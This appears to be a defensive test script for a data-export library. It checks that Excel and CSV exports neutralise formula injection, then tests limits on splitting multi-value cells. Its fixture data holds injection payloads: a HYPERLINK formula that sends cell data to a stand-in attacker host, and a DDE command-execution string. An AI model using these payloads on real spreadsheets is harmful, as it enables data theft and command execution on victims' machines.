# SEC-010 formula injection in export_excel/export_csv; C15 multivalue limits (positive check).
import sys, os
sys.path.insert(0, os.getcwd())
from common import *
from pathlib import Path
import pandas as pd, openpyxl
from aidatasetkit.visualization.exports import export_excel, export_csv
F=Path(os.getcwd())/'_fixtures'
evil=pd.DataFrame({'name':['=HYPERLINK("http://attacker.invalid/?d="&B2,"click")',"+cmd|' /C calc'!A0",'@SUM(1+1)','-2+3','plain'],'v':[1,2,3,4,5]})
x=F/'export.xlsx'; c=F/'export.csv'
r1=export_excel(evil,x); r2=export_csv(evil,c)
ws=openpyxl.load_workbook(x).active
for row in ws.iter_rows(min_row=2,max_col=1):
    cell=row[0]; print('xlsx',cell.coordinate,'data_type=',cell.data_type,'value=',repr(cell.value)[:60])
print('csv lines:', c.read_text().splitlines()[1:4])
print('ExportResult limitations:', r1.limitations, r2.limitations)
x.unlink(); c.unlink()
print('== multivalue limits ==')
from aidatasetkit.transform.multivalue import split_multi_value, multi_value_frequencies, MultiValueLimits, MultiValuePolicy
df=pd.DataFrame({'s':['a,b,c']*10})
attempt('max_values_per_cell=2, cell with 3 values', lambda: split_multi_value(df,'s',policy=MultiValuePolicy(delimiters=(',',)),limits=MultiValueLimits(max_values_per_cell=2)).values.shape)
attempt('max_total_values=20, 30 values', lambda: split_multi_value(df,'s',policy=MultiValuePolicy(delimiters=(',',)),limits=MultiValueLimits(max_total_values=20)).values.shape)
attempt('max_cell_length=4, 5-char cells', lambda: split_multi_value(df,'s',policy=MultiValuePolicy(delimiters=(',',)),limits=MultiValueLimits(max_cell_length=4)).values.shape)
attempt('max_rows=5, 10 rows', lambda: split_multi_value(df,'s',policy=MultiValuePolicy(delimiters=(',',)),limits=MultiValueLimits(max_rows=5)).values.shape)
